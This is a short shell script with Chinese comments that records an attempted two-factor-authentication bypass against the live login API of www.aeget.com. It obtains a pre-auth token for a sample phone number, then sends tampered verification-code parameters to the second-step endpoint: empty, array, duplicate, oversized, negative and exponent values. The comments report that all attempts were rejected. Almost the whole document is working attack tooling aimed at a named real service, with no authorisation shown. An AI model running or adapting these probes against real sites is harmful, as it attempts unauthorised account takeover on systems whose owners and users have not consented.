# aeget / uc-p 登录栈 2FA 第二步（参数级绕过阴性）
# 2026-11-18 实测（www.aeget.com），10 次单发
BASE=https://www.aeget.com
UA="${ARTEX_UA:-Mozilla/5.0}"
T=$(curl -s -X POST "$BASE/uc/p/oauth/third/before" \
  -H "User-Agent: $UA" -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'platform: web' -H 'version: 1.6.8' -H 'tenantId: 4' \
  --data 'username=13000000001&telCountryCode=86' | python3 -c 'import json,sys;print(json.load(sys.stdin)["data"]["msg"])')
for BODY in "prefixAuth=$T" \
            "prefixAuth=$T&phoneCode=000000" \
            "prefixAuth=$T&googleCode=&phoneCode=&emailCode=" \
            "prefixAuth=$T&phoneCode[]=000000" \
            "prefixAuth=$T&phoneCode=000000&phoneCode=123456" \
            "prefixAuth=$T&phoneCode=$(printf '9%.0s' {1..40})" \
            "prefixAuth=$T&phoneCode=-1" \
            "prefixAuth=$T&phoneCode=1e6"; do
  curl -s -o /dev/null -w "%{http_code} %{size_download}\n" -X POST "$BASE/uc/p/login/second" \
    -H "User-Agent: $UA" -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'platform: web' -H 'version: 1.6.8' -H 'tenantId: 4' --data "$BODY"
  sleep 3
done
# 结果：全部 200 / 58 字节 {"code":-1,"msg":"Verification of code fails","data":null}
# 仅 JSON body -> 200 / 50 字节 invalid_prefixAuth（JSON 不绑定 @RequestParam）